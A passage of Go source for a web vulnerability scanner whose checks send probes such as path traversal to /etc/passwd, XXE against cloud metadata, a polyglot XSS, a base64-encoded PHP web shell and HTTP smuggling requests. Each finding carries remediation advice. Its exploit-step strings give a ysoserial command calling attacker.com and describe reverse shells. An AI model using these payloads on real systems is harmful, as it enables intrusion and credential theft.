				})}
			}
		}
	}
	return nil
}

func (s *Scanner) checkSubdomainTakeover(target string, client *http.Client) []Finding {
	resp, err := client.Get(target)
	if err != nil {
		return nil
	}
	defer resp.Body.Close()
	body, _ := io.ReadAll(io.LimitReader(resp.Body, 16384))
	bodyStr := string(body)
	fingerprints := map[string]string{
		"There is no app here": "Heroku",
		"No such app":          "Heroku",
		"The requested URL was not found on this server": "GitHub Pages",
		"There isn't a GitHub Pages site here":           "GitHub Pages",
		"This page does not exist":                       "Tumblr",
		"Sorry, We Couldn't Find That Page":              "Shopify",
		"The resource cannot be found":                   "Azure",
		"NoSuchBucket":                                   "AWS S3",
		"The specified bucket does not exist":            "AWS S3",
		"Domain not configured":                          "Fastly",
		"Fastly error: unknown domain":                   "Fastly",
	}
	for fp, service := range fingerprints {
		if strings.Contains(bodyStr, fp) {
			cves := LookupCVEs("subdomain-takeover", s.CVEDBPath)
			return []Finding{withRaw(resp, bodyStr, Finding{
				CheckName:  "subdomain-takeover",
				Severity:   SeverityHigh,
				CVSS:       8.1,
				Confidence: ConfidenceHigh,
				URL:        target,
				Evidence:   fmt.Sprintf("Service fingerprint for %s: %q", service, fp),
				Description: fmt.Sprintf("Subdomain takeover via %s: the DNS record points to a %s service that is no longer claimed. "+
					"An attacker can register the service and serve malicious content on this domain.", service, service),
				Remediation: "Remove dangling DNS records for decommissioned services. " +
					"Audit DNS for CNAME records pointing to unclaimed external services. " +
					"Implement a DNS monitoring process.",
				PoC: fmt.Sprintf("# Register the %s service for %s and serve content\n"+
					"# Victims visiting %s will receive attacker-controlled content", service, target, target),
				ExploitSteps: []string{
					fmt.Sprintf("1. Verify: CNAME points to %s but service is unclaimed", service),
					fmt.Sprintf("2. Create a free %s account/app matching the CNAME target hostname", service),
					"3. Deploy malicious content (phishing, malware, session cookie theft via same-origin)",
					"4. Target same-origin: steal cookies/localStorage from parent domain if HttpOnly not set",
				},
				CVEs:       cves,
				References: []string{"https://github.com/EdOverflow/can-i-take-over-xyz", "https://0xpatrik.com/subdomain-takeover/"},
			})}
		}
	}
	return nil
}

func (s *Scanner) checkTomcatPathConfusion(target string, client *http.Client) []Finding {
	paths := []string{
		"/;/WEB-INF/web.xml",
		"/admin;.js/",
		"/..;/WEB-INF/web.xml",
		"/;param=value/WEB-INF/",
	}
	for _, p := range paths {
		u := targetBase(target) + p
		body, resp, err := doGet(client, u)
		if err != nil || resp == nil {
			continue
		}
		if resp.StatusCode == 200 && (strings.Contains(body, "web-app") || strings.Contains(body, "<servlet>") ||
			strings.Contains(body, "WEB-INF")) {
			cves := LookupCVEs("tomcat-path-confusion", s.CVEDBPath)
			return []Finding{withRaw(resp, body, Finding{
				CheckName:  "tomcat-path-confusion",
				Severity:   SeverityHigh,
				CVSS:       7.5,
				Confidence: ConfidenceHigh,
				URL:        u,
				Payload:    p,
				Evidence:   truncate(body, 300),
				Description: "Apache Tomcat path confusion / partial path bypass: semicolon-encoded segments and ..;/ " +
					"bypass access controls defined in web.xml and URL-based security filters, " +
					"exposing protected resources like WEB-INF configuration.",
				Remediation: "Upgrade Apache Tomcat to a patched version. " +
					"Implement security controls at the Servlet level, not URL-pattern based. " +
					"Block requests containing ;/ or ..;/ patterns.",
				PoC: fmt.Sprintf("curl -v '%s'", u),
				ExploitSteps: []string{
					"1. Test path confusion: GET /;/WEB-INF/web.xml — bypasses URL-based security filter",
					"2. Read web.xml to discover all servlets, mappings, and security constraints",
					"3. Bypass authentication on admin endpoints: /admin;.js → Tomcat strips ;.js, routes to /admin",
					"4. Chain with other vulnerabilities: access management console, deploy WAR files",
				},
				CVEs:       cves,
				References: []string{"https://www.baeldung.com/tomcat-security-considerations", "https://owasp.org/www-project-web-security-testing-guide/"},
			})}
		}
	}
	return nil
}

func (s *Scanner) checkNginxAliasTraversal(target string, client *http.Client) []Finding {
	// Nginx alias traversal: if location /files { alias /var/data/; } then
	// GET /files../etc/passwd accesses /var/data/../etc/passwd
	paths := []string{
		"/files../etc/passwd",
		"/static../etc/passwd",
		"/assets../etc/passwd",
		"/media../etc/passwd",
		"/uploads../etc/passwd",
		"/img../etc/passwd",
	}
	for _, p := range paths {
		u := targetBase(target) + p
		body, resp, err := doGet(client, u)
		if err != nil || resp == nil {
			continue
		}
		if resp.StatusCode == 200 && strings.Contains(body, "root:") {
			cves := LookupCVEs("nginx-alias-traversal", s.CVEDBPath)
			return []Finding{withRaw(resp, body, Finding{
				CheckName:  "nginx-alias-traversal",
				Severity:   SeverityHigh,
				CVSS:       7.5,
				Confidence: ConfidenceHigh,
				URL:        u,
				Payload:    p,
				Evidence:   truncate(body, 300),
				Description: "Nginx alias path traversal: when location block uses 'alias' directive without trailing slash, " +
					"a traversal segment can escape the intended directory and read arbitrary files.",
				Remediation: "Ensure alias directives end with trailing slash. " +
					"Use 'root' directive instead of 'alias' where possible. " +
					"Apply Nginx 'alias' security guidelines from official documentation.",
				PoC: fmt.Sprintf("curl -v '%s'", u),
				ExploitSteps: []string{
					"1. Identify static file location prefixes (common: /static, /files, /assets, /media)",
					"2. Append ../ after the prefix without separating slash: GET /static../etc/passwd",
					"3. Nginx resolves to /var/www/static/../etc/passwd = /etc/passwd",
					"4. Read sensitive files: /etc/shadow, application configs, private keys",
				},
				CVEs:       cves,
				References: []string{"https://i.blackhat.com/us-18/Wed-August-8/us-18-Orange-Tsai-Breaking-Parser-Logic-Take-Your-Path-Normalization-Off-And-Pop-0days-Out-2.pdf"},
			})}
		}
	}
	return nil
}

// ============================================================
//  HTTP Protocol Checks
// ============================================================

func (s *Scanner) checkHTTPSmugglingCLTE(target string, client *http.Client) []Finding {
	// CL.TE: front-end uses Content-Length, back-end uses Transfer-Encoding
	payload := "POST / HTTP/1.1\r\n" +
		"Host: " + extractHost(target) + "\r\n" +
		"Content-Length: 6\r\n" +
		"Transfer-Encoding: chunked\r\n\r\n" +
		"0\r\n\r\nX"
	req, err := http.NewRequest("POST", target, strings.NewReader(payload))
	if err != nil {
		return nil
	}
	req.Header.Set("Content-Type", "application/x-www-form-urlencoded")
	start := time.Now()
	resp, err := client.Do(req)
	elapsed := time.Since(start)
	if err == nil {
		defer resp.Body.Close()
	}
	if elapsed > 4*time.Second {
		cves := LookupCVEs("smuggling-clte", s.CVEDBPath)
		return []Finding{withRaw(resp, "", Finding{
			CheckName:  "smuggling-clte",
			Severity:   SeverityCritical,
			CVSS:       9.8,
			Confidence: ConfidenceMedium,
			URL:        target,
			Payload:    "CL.TE smuggling probe",
			Evidence:   fmt.Sprintf("Response delayed %.1fs — back-end waiting for CL.TE smuggled chunk", elapsed.Seconds()),
			Description: "HTTP Request Smuggling (CL.TE): front-end server uses Content-Length, back-end uses Transfer-Encoding. " +
				"Allows poisoning of back-end request queue, session hijacking, cache poisoning, and auth bypass.",
			Remediation: "Configure all servers in the chain to use the same HTTP body parsing (prefer Transfer-Encoding). " +
				"Enable 'reuse_connections off' in nginx. Use HTTP/2 end-to-end (eliminates CL/TE ambiguity).",
			PoC: fmt.Sprintf("# Send via netcat to preserve raw bytes:\necho -e '%s' | nc -q2 %s 80",
				strings.ReplaceAll(payload, "\r\n", "\\r\\n"), extractHost(target)),
			ExploitSteps: []string{
				"1. CL.TE probe: send ambiguous request with both Content-Length and Transfer-Encoding",
				"2. Time delay confirms back-end is waiting for additional chunk data",
				"3. Poison: prefix 'GET /admin HTTP/1.1\\r\\nHost: internal\\r\\n\\r\\n' into next victim's request",
				"4. Capture victim requests by poisoning with partial request prefix",
			},
			CVEs:       cves,
			References: []string{"https://portswigger.net/web-security/request-smuggling"},
		})}
	}
	return nil
}

func (s *Scanner) checkWebSocketHijack(target string, client *http.Client) []Finding {
	// Check if WebSocket upgrade is possible without Origin validation
	wsTarget := strings.Replace(target, "https://", "wss://", 1)
	wsTarget = strings.Replace(wsTarget, "http://", "ws://", 1)
	req, err := http.NewRequest("GET", target, nil)
	if err != nil {
		return nil
	}
	req.Header.Set("Upgrade", "websocket")
	req.Header.Set("Connection", "Upgrade")
	req.Header.Set("Sec-WebSocket-Version", "13")
	req.Header.Set("Sec-WebSocket-Key", base64.StdEncoding.EncodeToString([]byte("pry-ws-probe-123456=")))
	req.Header.Set("Origin", "https://evil.example.com")
	resp, err := client.Do(req)
	if err != nil {
		return nil
	}
	defer resp.Body.Close()
	if resp.StatusCode == 101 {
		cves := LookupCVEs("websocket-hijack", s.CVEDBPath)
		return []Finding{withRaw(resp, "", Finding{
			CheckName:  "websocket-hijack",
			Severity:   SeverityHigh,
			CVSS:       8.1,
			Confidence: ConfidenceHigh,
			URL:        wsTarget,
			Evidence:   "WebSocket upgrade from cross-origin (evil.example.com) succeeded (HTTP 101)",
			Description: "Cross-Site WebSocket Hijacking (CSWSH): the WebSocket handshake does not validate the Origin header. " +
				"An attacker can initiate a WebSocket connection from a malicious page using the victim's session cookies, " +
				"intercepting bidirectional communication.",
			Remediation: "Validate the Origin header server-side during WebSocket handshake. " +
				"Maintain a strict allowlist of trusted origins. " +
				"Use CSRF tokens in the WebSocket handshake URL.",
			PoC: fmt.Sprintf("curl -v -H 'Upgrade: websocket' -H 'Connection: Upgrade' "+
				"-H 'Origin: https://evil.example.com' "+
				"-H 'Sec-WebSocket-Version: 13' "+
				"-H 'Sec-WebSocket-Key: cHJvdGV1cy13cy1wcm9iZS0xMjM0NTY' '%s'", target),
			ExploitSteps: []string{
				"1. Confirm: handshake from cross-origin returns HTTP 101 Switching Protocols",
				"2. Host malicious HTML page with JavaScript WebSocket client",
				"3. Victim visits page — JS opens WS to target using victim's session cookies",
				"4. Attacker receives all WebSocket messages: read chat, commands, real-time data",
				"5. Send messages as victim through the hijacked connection",
			},
			CVEs:       cves,
			References: []string{"https://portswigger.net/web-security/websockets/cross-site-websocket-hijacking"},
		})}
	}
	return nil
}

func (s *Scanner) checkHTTPParamPollution(target string, client *http.Client) []Finding {
	// Duplicate parameter test: different servers handle duplicate params differently
	u, err := url.Parse(target)
	if err != nil {
		return nil
	}
	q := u.Query()
	if len(q) == 0 {
		q.Set("id", "1")
	}
	// Build URL with duplicate param
	origURL := target
	first := ""
	for k := range q {
		first = k
		break
	}
	dupURL := origURL + "&" + first + "=HPPTEST"
	bodyOrig, respOrig, errOrig := doGet(client, origURL)
	bodyDup, respDup, errDup := doGet(client, dupURL)
	if errOrig != nil || errDup != nil || respOrig == nil || respDup == nil {
		return nil
	}
	if respOrig.StatusCode == respDup.StatusCode && bodyOrig != bodyDup && strings.Contains(bodyDup, "HPPTEST") {
		return []Finding{withRaw(respDup, bodyDup, Finding{
			CheckName:  "http-param-pollution",
			Severity:   SeverityMedium,
			CVSS:       5.0,
			Confidence: ConfidenceMedium,
			URL:        dupURL,
			Parameter:  first,
			Payload:    first + "=HPPTEST",
			Evidence:   "Duplicate parameter value HPPTEST reflected in response",
			Description: "HTTP Parameter Pollution: duplicate parameters produce different server behaviour, " +
				"potentially bypassing input validation, WAF rules, or server-side logic " +
				"when parameter handling differs between proxies and application servers.",
			Remediation: "Explicitly handle duplicate parameters in application code. " +
				"Define clear parameter precedence (first, last, or rejection). " +
				"Use framework-level parameter validation that rejects duplicates.",
			PoC:        fmt.Sprintf("curl '%s'", dupURL),
			References: []string{"https://owasp.org/www-project-web-security-testing-guide/"},
		})}
	}
	return nil
}

// ============================================================
//  Passive Browser-Security Checks
// ============================================================

func (s *Scanner) checkClickjacking(target string, client *http.Client) []Finding {
	bodyStr, resp, err := doGet(client, target)
	if err != nil || resp == nil || resp.StatusCode != 200 {
		return nil
	}
	xfo := resp.Header.Get("X-Frame-Options")
	csp := resp.Header.Get("Content-Security-Policy")
	hasFrameProtection := xfo != "" || strings.Contains(strings.ToLower(csp), "frame-ancestors")
	if !hasFrameProtection {
		return []Finding{withRaw(resp, bodyStr, Finding{
			CheckName:  "clickjacking",
			Severity:   SeverityMedium,
			CVSS:       4.3,
			Confidence: ConfidenceHigh,
			URL:        target,
			Evidence:   "No X-Frame-Options or CSP frame-ancestors directive found",
			Description: "Clickjacking: the page can be embedded in an iframe on a malicious site. " +
				"Attackers overlay transparent UI elements to trick users into unintended actions " +
				"(fund transfers, settings changes, account deletion).",
			Remediation: "Add X-Frame-Options: DENY or SAMEORIGIN response header. " +
				"Or use Content-Security-Policy: frame-ancestors 'none' (supersedes X-Frame-Options).",
			PoC:        fmt.Sprintf("<iframe src=\"%s\" style=\"opacity:0.1;position:absolute;top:0;left:0;width:100%%;height:100%%\"></iframe>", target),
			References: []string{"https://owasp.org/www-community/attacks/Clickjacking"},
		})}
	}
	return nil
}

func (s *Scanner) checkCORSNullOrigin(target string, client *http.Client) []Finding {
	req, err := http.NewRequest("GET", target, nil)
	if err != nil {
		return nil
	}
	req.Header.Set("Origin", "null")
	resp, err := client.Do(req)
	if err != nil {
		return nil
	}
	defer resp.Body.Close()
	body, _ := io.ReadAll(io.LimitReader(resp.Body, 1<<20))
	acao := resp.Header.Get("Access-Control-Allow-Origin")
	acac := resp.Header.Get("Access-Control-Allow-Credentials")
	if acao == "null" && strings.ToLower(acac) == "true" {
		cves := LookupCVEs("cors-null-origin", s.CVEDBPath)
		return []Finding{withRaw(resp, string(body), Finding{
			CheckName:  "cors-null-origin",
			Severity:   SeverityHigh,
			CVSS:       8.1,
			Confidence: ConfidenceHigh,
			URL:        target,
			Evidence:   "ACAO: null + ACAC: true — null origin allowed with credentials",
			Description: "CORS null origin with credentials: the server allows cross-origin requests from the 'null' origin " +
				"(sent by sandboxed iframes, local file:// pages, and data: URIs) with credentials. " +
				"An attacker can exfiltrate sensitive data via a sandboxed iframe on a malicious page.",
			Remediation: "Never allowlist the 'null' origin. " +
				"Maintain an explicit allowlist of trusted origins. " +
				"Do not reflect arbitrary Origin values back as ACAO.",
			PoC: fmt.Sprintf("curl -H 'Origin: null' -v '%s'", target),
			ExploitSteps: []string{
				"1. Host a page with <iframe sandbox='allow-scripts allow-same-origin' src='data:text/html,...'>",
				"2. Inner iframe has null Origin — can send credentialed XHR to target",
				"3. Browser includes session cookies, server returns ACAO: null + ACAC: true",
				"4. Exfiltrate JSON response to attacker server",
			},
			CVEs:       cves,
			References: []string{"https://portswigger.net/web-security/cors"},
		})}
	}
	return nil
}

func (s *Scanner) checkCookieFlags(target string, client *http.Client) []Finding {
	bodyStr, resp, err := doGet(client, target)
	if err != nil || resp == nil {
		return nil
	}
	var findings []Finding
	for _, setCookie := range resp.Header["Set-Cookie"] {
		lower := strings.ToLower(setCookie)
		if !strings.Contains(lower, "httponly") {
			name := strings.Split(setCookie, "=")[0]
			findings = append(findings, withRaw(resp, bodyStr, Finding{
				CheckName:  "cookie-flags",
				Severity:   SeverityMedium,
				CVSS:       4.3,
				Confidence: ConfidenceHigh,
				URL:        target,
				Evidence:   fmt.Sprintf("Cookie missing HttpOnly flag: %s", name),
				Description: "Cookie missing HttpOnly flag: JavaScript can read this cookie via document.cookie, " +
					"enabling theft via XSS attacks.",
				Remediation: "Set HttpOnly flag on all session and authentication cookies: Set-Cookie: session=X; HttpOnly; Secure; SameSite=Strict",
				References:  []string{"https://owasp.org/www-community/HttpOnly"},
			}))
		}
		if !strings.Contains(lower, "secure") && (strings.HasPrefix(target, "https://")) {
			name := strings.Split(setCookie, "=")[0]
			findings = append(findings, withRaw(resp, bodyStr, Finding{
				CheckName:  "cookie-flags",
				Severity:   SeverityMedium,
				CVSS:       4.3,
				Confidence: ConfidenceHigh,
				URL:        target,
				Evidence:   fmt.Sprintf("Cookie missing Secure flag on HTTPS endpoint: %s", name),
				Description: "Cookie missing Secure flag: the cookie may be transmitted over HTTP if downgraded, " +
					"enabling interception on non-TLS connections.",
				Remediation: "Add Secure flag to all cookies on HTTPS endpoints.",
				References:  []string{"https://owasp.org/www-community/controls/SecureCookieAttribute"},
			}))
		}
		if !strings.Contains(lower, "samesite") {
			name := strings.Split(setCookie, "=")[0]
			findings = append(findings, withRaw(resp, bodyStr, Finding{
				CheckName:   "cookie-flags",
				Severity:    SeverityLow,
				CVSS:        3.1,
				Confidence:  ConfidenceHigh,
				URL:         target,
				Evidence:    fmt.Sprintf("Cookie missing SameSite attribute: %s", name),
				Description: "Cookie missing SameSite attribute: CSRF attacks may include this cookie in cross-site requests.",
				Remediation: "Set SameSite=Strict or SameSite=Lax on all session cookies.",
				References:  []string{"https://owasp.org/www-community/SameSite"},
			}))
		}
	}
	return findings
}

func (s *Scanner) checkHSTSMissing(target string, client *http.Client) []Finding {
	if !strings.HasPrefix(target, "https://") {
		return nil
	}
	bodyStr, resp, err := doGet(client, target)
	if err != nil || resp == nil {
		return nil
	}
	hsts := resp.Header.Get("Strict-Transport-Security")
	if hsts == "" {
		return []Finding{withRaw(resp, bodyStr, Finding{
			CheckName:  "hsts-missing",
			Severity:   SeverityMedium,
			CVSS:       4.3,
			Confidence: ConfidenceHigh,
			URL:        target,
			Evidence:   "Strict-Transport-Security header absent on HTTPS response",
			Description: "HSTS not configured: browsers may downgrade HTTPS to HTTP on subsequent requests, " +
				"enabling SSL stripping attacks (sslstrip) that intercept credentials in plaintext.",
			Remediation: "Add: Strict-Transport-Security: max-age=31536000; includeSubDomains; preload",
			References:  []string{"https://owasp.org/www-community/controls/HTTP_Strict_Transport_Security_Cheat_Sheet"},
		})}
	}
	return nil
}

// ============================================================
//  Advanced Injection Checks
// ============================================================

func (s *Scanner) checkPHPLFIWrapper(target string, client *http.Client) []Finding {
	wrappers := []string{
		"php://filter/convert.base64-encode/resource=/etc/passwd",
		"php://filter/read=string.toupper/resource=/etc/passwd",
		"data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUWydjbWQnXSk7ID8+",
	}
	params := paramsOr(target, "page", "file", "path", "template", "include", "module", "lang")
	for _, param := range params {
		for _, wrapper := range wrappers {
			testURL := injectParam(target, param, wrapper)
			body, resp, err := doGet(client, testURL)
			if err != nil || resp == nil || resp.StatusCode != 200 {
				continue
			}
			// php://filter/base64-encode of /etc/passwd starts with cm9vd (base64 of "root")
			if strings.Contains(body, "cm9vd") || strings.Contains(body, "ROOT:") {
				cves := LookupCVEs("php-lfi-wrapper", s.CVEDBPath)
				return []Finding{withRaw(resp, body, Finding{
					CheckName:  "php-lfi-wrapper",
					Severity:   SeverityCritical,
					CVSS:       9.1,
					Confidence: ConfidenceHigh,
					URL:        testURL,
					Parameter:  param,
					Payload:    wrapper,
					Evidence:   truncate(body, 300),
					Description: "PHP LFI with wrapper: php://filter allows base64-encoded file reads of any server file. " +
						"Read /etc/passwd, application source code, config files with credentials, SSH private keys.",
					Remediation: "Validate file inclusion parameters against an explicit allowlist. " +
						"Disable dangerous PHP wrappers: allow_url_include=Off, allow_url_fopen=Off. " +
						"Use basename() to restrict path components.",
					PoC: fmt.Sprintf("curl '%s' | base64 -d", testURL),
					ExploitSteps: []string{
						"1. Confirm LFI: php://filter/convert.base64-encode/resource=/etc/passwd returns base64 data",
						"2. Decode: curl URL | base64 -d — reveals /etc/passwd contents",
						"3. Read sensitive files: /etc/shadow, /var/www/html/config.php, .env",
						"4. Escalate to RCE via log poisoning: include access_log after injecting PHP code into User-Agent",
					},
					CVEs:       cves,
					References: []string{"https://www.php.net/manual/en/wrappers.php.php", "https://owasp.org/www-project-web-security-testing-guide/"},
				})}
			}
		}
	}
	return nil
}

func (s *Scanner) checkXXEParameterEntity(target string, client *http.Client) []Finding {
	payload := `<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY % xxe SYSTEM "http://169.254.169.254/latest/meta-data/">%xxe;]><foo>&xxe;</foo>`
	body, resp, err := doPost(client, target, "application/xml", payload)
	if err != nil || resp == nil || resp.StatusCode == 400 || resp.StatusCode == 405 {
		return nil
	}
	if strings.Contains(body, "ami-") || strings.Contains(body, "instance-id") ||
		strings.Contains(body, "security-credentials") {
		cves := LookupCVEs("xxe-parameter-entity", s.CVEDBPath)
		return []Finding{withRaw(resp, body, Finding{
			CheckName:  "xxe-parameter-entity",
			Severity:   SeverityCritical,
			CVSS:       9.1,
			Confidence: ConfidenceHigh,
			URL:        target,
			Payload:    payload,
			Evidence:   truncate(body, 400),
			Description: "XXE via parameter entity: out-of-band or in-band XML external entity injection using % parameter entities, " +
				"enabling server-side request forgery and file disclosure.",
			Remediation: "Disable external entity processing in XML parser configuration. " +
				"For Java: factory.setFeature(\"http://xml.org/sax/features/external-general-entities\", false). " +
				"Use JSON APIs where possible to eliminate XML parsing.",
			PoC: fmt.Sprintf("curl -X POST -H 'Content-Type: application/xml' -d '%s' '%s'", payload, target),
			ExploitSteps: []string{
				"1. POST XML with external entity reference to OOB or internal URL",
				"2. Server-side parser fetches the URI and includes content in response",
				"3. Target metadata API for cloud credential extraction",
				"4. Use file:///etc/passwd for local file read (if in-band XXE)",
			},
			CVEs:       cves,
			References: []string{"https://portswigger.net/web-security/xxe"},
		})}
	}
	return nil
}

func (s *Scanner) checkJavaDeserialization(target string, client *http.Client) []Finding {
	// Java serialized object magic bytes: AC ED 00 05
	magicB64 := base64.StdEncoding.EncodeToString([]byte("\xac\xed\x00\x05"))
	payloads := []struct {
		data        string
		contentType string
	}{
		{magicB64, "application/x-java-serialized-object"},
		{magicB64, "application/octet-stream"},
	}
	for _, p := range payloads {
		decoded, _ := base64.StdEncoding.DecodeString(p.data)
		body, resp, err := doPost(client, target, p.contentType, string(decoded))
		if err != nil || resp == nil {
			continue
		}
		if resp.StatusCode == 500 && (strings.Contains(body, "ClassNotFoundException") ||
			strings.Contains(body, "java.io") || strings.Contains(body, "ObjectInputStream") ||
			strings.Contains(body, "Deserialization")) {
			cves := LookupCVEs("java-deserialization", s.CVEDBPath)
			return []Finding{withRaw(resp, body, Finding{
				CheckName:  "java-deserialization",
				Severity:   SeverityCritical,
				CVSS:       9.8,
				Confidence: ConfidenceHigh,
				URL:        target,
				Payload:    p.contentType,
				Evidence:   truncate(body, 300),
				Description: "Java deserialization endpoint detected: the server processes serialized Java objects. " +
					"Using ysoserial gadget chains (CommonsCollections, Spring, Groovy) achieves unauthenticated RCE.",
				Remediation: "Avoid deserializing untrusted data. " +
					"If required, use a deserialization filter (ObjectInputFilter in Java 9+). " +
					"Apply SerialKiller or NotSoSerial agent to block dangerous gadget chains. " +
					"Upgrade affected libraries (Commons Collections 3.2.2+, Spring 4.3.5+).",
				PoC: "# Generate payload with ysoserial:\n" +
					"java -jar ysoserial.jar CommonsCollections1 'id' > payload.bin\n" +
					fmt.Sprintf("curl -X POST -H 'Content-Type: application/x-java-serialized-object' --data-binary @payload.bin '%s'", target),
				ExploitSteps: []string{
					"1. Confirm: server returns ClassNotFoundException or similar on malformed Java object",
					"2. Identify available gadget chains: check server libraries (Commons Collections, Spring, Groovy)",
					"3. Generate exploit: java -jar ysoserial.jar CommonsCollections1 'curl attacker.com/ping' > payload.bin",
					"4. Send: curl -X POST --data-binary @payload.bin -H 'Content-Type: application/x-java-serialized-object' TARGET",
					"5. Confirm RCE via OOB callback, then upgrade to reverse shell",
				},
				CVEs:       cves,
				References: []string{"https://github.com/frohoff/ysoserial", "https://portswigger.net/web-security/deserialization"},
			})}
		}
	}
	return nil
}

// ============================================================
//  Enumeration / Logic Checks
// ============================================================

func (s *Scanner) checkUsernameEnumTiming(target string, client *http.Client) []Finding {
	userPaths := []string{"/login", "/api/login", "/auth/login", "/signin", "/api/signin", "/user/login"}
	validUser := "admin"
	invalidUser := "zzz_nonexistent_user_xyz_9999"
	for _, p := range userPaths {
		u := targetBase(target) + p
		times := make([]int64, 0, 6)
		bodies := make([]string, 0, 6)
		var lastResp *http.Response
		for _, user := range []string{validUser, invalidUser, validUser, invalidUser, validUser, invalidUser} {
			body := fmt.Sprintf(`{"username":"%s","password":"wrongpassword123!"}`, user)
			start := time.Now()
			respBody, resp, err := doPost(client, u, "application/json", body)
			elapsed := time.Since(start).Milliseconds()
			if err != nil {
				break
			}
			lastResp = resp
			times = append(times, elapsed)
			bodies = append(bodies, respBody)
		}
		if len(times) < 6 {
			continue
		}
		validAvg := (times[0] + times[2] + times[4]) / 3
		invalidAvg := (times[1] + times[3] + times[5]) / 3
		diff := validAvg - invalidAvg
		if diff < 0 {
			diff = -diff
		}
		if diff > 200 {
			return []Finding{withRaw(lastResp, bodies[len(bodies)-1], Finding{
				CheckName:  "username-enum-timing",
				Severity:   SeverityMedium,
				CVSS:       5.3,
				Confidence: ConfidenceMedium,
				URL:        u,
				Evidence:   fmt.Sprintf("Valid user avg: %dms, Invalid user avg: %dms, diff: %dms", validAvg, invalidAvg, diff),
				Description: "Username enumeration via timing: login responses for valid usernames are measurably slower " +
					"(or faster) than for invalid ones due to password hashing (bcrypt/scrypt) only executed for valid accounts.",
				Remediation: "Apply constant-time comparison for login failures. " +
					"Always hash the password regardless of whether the user exists (dummy hash comparison). " +
					"Add uniform artificial delay to all login responses.",
				PoC: fmt.Sprintf("curl -X POST -H 'Content-Type: application/json' -d '{\"username\":\"admin\",\"password\":\"wrong\"}' '%s'", u),
				ExploitSteps: []string{
					fmt.Sprintf("1. Timing difference of %dms detected — valid users take measurably longer", diff),
					"2. Automate: iterate username wordlist, measure response times",
					"3. Users with response time > threshold are valid accounts",
					"4. Use confirmed usernames for password spray or credential stuffing attacks",
				},
				References: []string{"https://owasp.org/www-project-web-security-testing-guide/"},
			})}
		}
		// Also check response body differences
		if len(bodies) >= 2 && bodies[0] != bodies[1] {
			return []Finding{withRaw(lastResp, bodies[len(bodies)-1], Finding{
				CheckName:  "username-enum-response",
				Severity:   SeverityMedium,
				CVSS:       5.3,
				Confidence: ConfidenceHigh,
				URL:        u,
				Evidence:   "Valid user response differs from invalid user response",
				Description: "Username enumeration via response difference: the application returns different error messages " +
					"or response bodies for valid vs invalid usernames, allowing attacker enumeration of user accounts.",
				Remediation: "Return a generic error message for all login failures regardless of whether the username exists. " +
					"Example: 'Invalid username or password'",
				PoC:        fmt.Sprintf("curl -X POST -H 'Content-Type: application/json' -d '{\"username\":\"admin\",\"password\":\"wrong\"}' '%s'", u),
				References: []string{"https://owasp.org/www-project-web-security-testing-guide/"},
			})}
		}
	}
	return nil
}

func (s *Scanner) checkBusinessLogicNegative(target string, client *http.Client) []Finding {
	// Test for negative quantity / price manipulation in e-commerce APIs
	payloads := []struct {
		body        string
		contentType string
	}{
		{`{"quantity":-1,"item_id":"1"}`, "application/json"},
		{`{"price":-100,"product_id":"1"}`, "application/json"},
		{`{"amount":-999,"currency":"USD"}`, "application/json"},
	}
	for _, p := range payloads {
		body, resp, err := doPost(client, target, p.contentType, p.body)
		if err != nil || resp == nil {
			continue
		}
		if resp.StatusCode == 200 && (strings.Contains(body, "success") || strings.Contains(body, "total") ||
			strings.Contains(body, "order") || strings.Contains(body, "cart")) {
			if strings.Contains(body, "-") {
				return []Finding{withRaw(resp, body, Finding{
					CheckName:  "business-logic-negative",
					Severity:   SeverityHigh,
					CVSS:       7.5,
					Confidence: ConfidenceMedium,
					URL:        target,
					Payload:    p.body,
					Evidence:   truncate(body, 300),
					Description: "Business logic flaw — negative value accepted: the application processes negative quantities or prices " +
						"without validation, potentially allowing price manipulation (negative total = credit) or inventory abuse.",
					Remediation: "Validate all numeric inputs server-side with strict minimum/maximum bounds. " +
						"Reject negative values for quantities and prices at the API layer. " +
						"Use unsigned integer types where applicable.",
					PoC:        fmt.Sprintf("curl -X POST -H 'Content-Type: %s' -d '%s' '%s'", p.contentType, p.body, target),
					References: []string{"https://owasp.org/www-project-web-security-testing-guide/"},
				})}
			}
		}
	}
	return nil
}

func (s *Scanner) checkXSSPolyglot(target string, client *http.Client) []Finding {
	return forParams(target, []string{"q"}, func(param string) []Finding {
		return s.checkXSSPolyglotParam(target, client, param)
	})
}

func (s *Scanner) checkXSSPolyglotParam(target string, client *http.Client, param string) []Finding {
	polyglot := "jaVasCript:/*-/*`/*`/*'/*\"/**/(/* */onerror=alert('xss') )//%0D%0A%0d%0a//</stYle/</titLe/</teXtarEa/</scRipt/--!>\\x3csVg/<sVg/oNloAd=alert('xss')//>"
	testURL := injectParam(target, param, polyglot)
	body, resp, err := doGet(client, testURL)
	if err != nil {
		return nil
	}
	// Only the polyglot's <svg> tag coming back unencoded executes; the
	// javascript:/onerror text alone is harmless once < and > are encoded.
	indicators := []string{"<svg/onload=alert("}
	for _, ind := range indicators {
		if rendersHTML(resp) && strings.Contains(strings.ToLower(body), ind) {
			cves := LookupCVEs("xss-reflected", s.CVEDBPath)
			return []Finding{withRaw(resp, body, Finding{
				CheckName:  "xss-polyglot",
				Severity:   SeverityHigh,
				CVSS:       7.4,
				Confidence: ConfidenceHigh,
				URL:        testURL,
				Parameter:  param,
				Payload:    polyglot,
				Evidence:   fmt.Sprintf("XSS polyglot indicator %q reflected unencoded", ind),
				Description: "XSS polyglot payload reflected: a polyglot XSS payload combining multiple bypass techniques " +
					"(HTML context, JavaScript context, attribute injection, CSS injection, comment bypass) was reflected unencoded.",
				Remediation: "Apply context-aware output encoding using a security library (e.g. OWASP Java Encoder, DOMPurify). " +
					"Implement Content-Security-Policy with strict-dynamic. " +
					"Never reflect raw user input in HTML without encoding.",
				PoC:        fmt.Sprintf("curl '%s'", testURL),
				CVEs:       cves,
				References: []string{"https://portswigger.net/web-security/cross-site-scripting"},
			})}
		}
	}
	return nil
}

func (s *Scanner) checkHTMLInjection(target string, client *http.Client) []Finding {
	return forParams(target, []string{"q"}, func(param string) []Finding {
		return s.checkHTMLInjectionParam(target, client, param)
	})
}

func (s *Scanner) checkHTMLInjectionParam(target string, client *http.Client, param string) []Finding {
	payload := `<h1>HTMLinjected</h1><a href="https://evil.example.com">click</a>`
	testURL := injectParam(target, param, payload)
	body, resp, err := doGet(client, testURL)
	if err != nil {
		return nil
	}
	if rendersHTML(resp) && strings.Contains(body, "<h1>HTMLinjected</h1>") {
		return []Finding{withRaw(resp, body, Finding{
